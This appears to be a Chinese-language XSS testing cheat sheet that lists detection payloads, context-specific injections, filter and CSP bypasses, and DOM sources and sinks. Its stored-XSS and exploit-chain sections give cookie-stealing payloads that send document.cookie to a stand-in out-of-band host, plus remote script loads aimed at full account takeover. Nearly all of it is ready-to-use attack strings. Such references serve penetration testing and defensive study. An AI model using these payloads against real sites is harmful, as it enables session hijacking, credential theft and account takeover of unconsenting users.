# XSS（反射型 / 存储型 / DOM）

## 1. 检测 payload（无过滤时按序）
- `<script>alert(1)</script>`
- `<img src=x onerror=alert(1)>`
- `<svg onload=alert(1)>`
- `<body onpageshow=alert(1)>`
- `"><img src=x onerror=alert(1)>`
- `'><svg/onload=alert(1)>`
- 唯一 marker：`"><svg onload=alert('XSS_7f3a')>`

判据：响应中 marker 原样（未编码）出现且上下文可执行（HTML/属性/JS 字符串）。

## 2. 上下文适配
| 上下文 | 示例注入 |
|---|---|
| HTML 文本 | `<img src=x onerror=alert(1)>` |
| 双引号属性 | `" onmouseover="alert(1)` |
| 单引号属性 | `' onmouseover='alert(1)` |
| `<script>` 内 | `';alert(1);//` 或 `</script><svg onload=alert(1)>` |
| href/src | `javascript:alert(1)`、`data:text/html,<script>alert(1)</script>` |
| 模板/JSON | `\");alert(1);//` |

## 3. 过滤绕过
- 标签黑名单：`<ScRiPt>`、`<scr<script>ipt>`、`<img/src=x/onerror=alert(1)>`
- 属性：`<svg/onload=alert(1)>`、`<details open ontoggle=alert(1)>`、`<marquee onstart=alert(1)>`
- 关键字：`alert` 过滤 → `prompt(1)`、`confirm(1)`、`window['al'+'ert'](1)`、`top['al'+'ert'](1)`
- 括号/引号：`onerror=location='javascript:alert(1)'`、`onload=eval(name)`
- 编码：HTML 实体 `&#x61;lert(1)`、JS unicode `\u0061lert(1)`、URL `%3Cscript%3E`、base64 `eval(atob('YWxlcnQoMSk='))`
- HTML5 新标签：`<video><source onerror=alert(1)>`、`<audio src onerror=alert(1)>`

## 4. DOM XSS 检测点
- 源：`location.hash/search`、`document.referrer`、`postMessage`、`localStorage`
- 汇：`innerHTML`、`outerHTML`、`document.write`、`eval`、`setTimeout(string)`、`jQuery.html()`
- 示例：`#<img src=x onerror=alert(1)>`；`javascript:/*--></title></style></textarea></script><svg onload=alert(1)>`

## 5. CSP 绕过
- 检查 `Content-Security-Policy` 是否含 `unsafe-inline`、`unsafe-eval`、`*`、`data:`。
- JSONP 端点：`<script src="/api/jsonp?callback=alert(1)//"></script>`
- Angular 库等：`{{constructor.constructor('alert(1)')()}}`（旧版 AngularJS）。
- 缺失 `base-uri`：`<base href="//evil.example/">` + 相对脚本。

## 6. 存储型 XSS
- 写入点：昵称、评论、个人资料、举报、日志、文件名、头像 URL、WebSocket 消息。
- 验证：提交 marker → 另一账号/管理员页面渲染 → 触发请求（`fetch('//OOB/?c='+document.cookie)`）。
- 盲打（管理后台）：XSS Hunter 类 OOB 载荷：
  `<script src=//OOB/x.js></script>` 或 `<img src=//OOB/?c=1>`

## 7. 利用链
- Cookie 窃取：`<script>new Image().src='//OOB/?c='+encodeURIComponent(document.cookie)</script>`
- 会话固定/CSRF token 读取 → 发起状态变更请求 → 完整 ATO。
- 判据：OOB 收到请求且包含目标 cookie/token；或 `alert(自定义marker)` 弹窗（人工/浏览器自动验证）。
